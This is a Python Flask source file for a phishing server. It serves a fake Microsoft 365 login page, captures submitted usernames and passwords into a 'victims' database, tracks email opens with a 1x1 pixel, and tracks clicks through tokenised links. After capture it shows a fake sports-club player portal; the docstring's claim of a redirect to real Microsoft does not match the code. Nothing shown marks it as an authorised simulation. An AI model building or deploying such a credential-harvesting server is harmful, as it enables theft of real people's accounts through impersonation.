"""
fake_login/app.py — Phishing credential-capture server.

Endpoints
---------
GET  /                      Redirect to /login/demo (convenience)
GET  /track/<token>         Log link_clicked, redirect to /login/<token>
GET  /login/<token>         Serve the fake Microsoft 365 login page
POST /login/<token>         Capture credentials, log event, redirect to real Microsoft
GET  /pixel/<token>.png     1x1 tracking pixel, log email_opened

Run on port 5001.
"""

import os
import sys

# ---------------------------------------------------------------------------
# Path bootstrap — make sure the tracker package is importable from here.
# campaign/fake_login/app.py  →  go up two levels to reach campaign/tracker
# ---------------------------------------------------------------------------
_CAMPAIGN_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
if _CAMPAIGN_DIR not in sys.path:
    sys.path.insert(0, _CAMPAIGN_DIR)

from tracker.db import init_db, log_event  # noqa: E402

from flask import (  # noqa: E402
    Flask,
    abort,
    make_response,
    redirect,
    render_template,
    request,
    url_for,
)

app = Flask(__name__)

# ---------------------------------------------------------------------------
# 1x1 transparent PNG (hard-coded bytes — no Pillow dependency needed)
# ---------------------------------------------------------------------------
_TRANSPARENT_PNG = (
    b"\x89PNG\r\n\x1a\n"                      # PNG signature
    b"\x00\x00\x00\rIHDR"                      # IHDR chunk length + type
    b"\x00\x00\x00\x01"                        # width  = 1
    b"\x00\x00\x00\x01"                        # height = 1
    b"\x08\x06"                                # bit depth 8, RGBA
    b"\x00\x00\x00"                            # compression/filter/interlace
    b"\x1f\x15\xc4\x89"                        # IHDR CRC
    b"\x00\x00\x00\nIDATx\x9cc\x00\x01\x00\x00\x05\x00\x01\r\n-\xb4"  # IDAT
    b"\x00\x00\x00\x00IEND\xaeB`\x82"         # IEND
)


def _ensure_victim(token: str) -> None:
    """Create a placeholder victim for this token if one doesn't exist yet.

    Prevents portal events from being silently dropped when the generator
    hasn't been run before the victim clicks the link.
    """
    from tracker.db import _connect
    with _connect() as conn:
        row = conn.execute(
            "SELECT id FROM victims WHERE token = ?", (token,)
        ).fetchone()
    if not row:
        import datetime
        with _connect() as conn:
            now = datetime.datetime.utcnow().isoformat(timespec="seconds")
            conn.execute(
                "INSERT OR IGNORE INTO victims (email, name, token, created_at) "
                "VALUES (?, ?, ?, ?)",
                (f"unknown-{token[:8]}@portal", f"Portal visitor [{token[:8]}]", token, now),
            )


def _get_client_ip() -> str:
    """Return the real client IP, respecting X-Forwarded-For if present."""
    forwarded = request.headers.get("X-Forwarded-For")
    if forwarded:
        return forwarded.split(",")[0].strip()
    return request.remote_addr or "unknown"


# ---------------------------------------------------------------------------
# Routes
# ---------------------------------------------------------------------------

@app.route("/")
def index():
    """Convenience redirect so the server root does something useful."""
    return redirect(url_for("login_page", token="demo"))


@app.route("/track/<token>")
def track_click(token):
    """Log a link_clicked event then forward the victim to the login page."""
    _ensure_victim(token)
    log_event(
        token=token,
        event_type="link_clicked",
        ip=_get_client_ip(),
        user_agent=request.headers.get("User-Agent", ""),
    )
    return redirect(url_for("login_page", token=token))


@app.route("/login/<token>", methods=["GET"])
def login_page(token):
    """Render the fake Microsoft 365 login page."""
    return render_template("login.html", token=token)


@app.route("/login/<token>", methods=["POST"])
def login_submit(token):
    """Capture submitted credentials, log them, then redirect to real Microsoft."""
    username = request.form.get("username", "").strip()
    password = request.form.get("password", "").strip()

    import json
    payload = json.dumps({"username": username, "password": password})

    _ensure_victim(token)
    log_event(
        token=token,
        event_type="credentials_submitted",
        ip=_get_client_ip(),
        user_agent=request.headers.get("User-Agent", ""),
        data=payload,
    )

    return redirect(url_for("portal", token=token), code=302)


@app.route("/portal/<token>")
def portal(token):
    """Fake Ottawa Centaurs Player Portal — shown after credential capture."""
    return render_template("portal.html", token=token)


@app.route("/pixel/<token>.png")
def tracking_pixel(token):
    """Serve a 1x1 transparent PNG and log the email_opened event."""
    _ensure_victim(token)
    log_event(
        token=token,
        event_type="email_opened",
        ip=_get_client_ip(),
        user_agent=request.headers.get("User-Agent", ""),
    )
    response = make_response(_TRANSPARENT_PNG)
    response.headers["Content-Type"] = "image/png"
    response.headers["Cache-Control"] = "no-store, no-cache, must-revalidate"
    response.headers["Pragma"] = "no-cache"
    return response


# ---------------------------------------------------------------------------
# Entry point
# ---------------------------------------------------------------------------

if __name__ == "__main__":
    init_db()
    app.run(host="0.0.0.0", port=5001, debug=False)
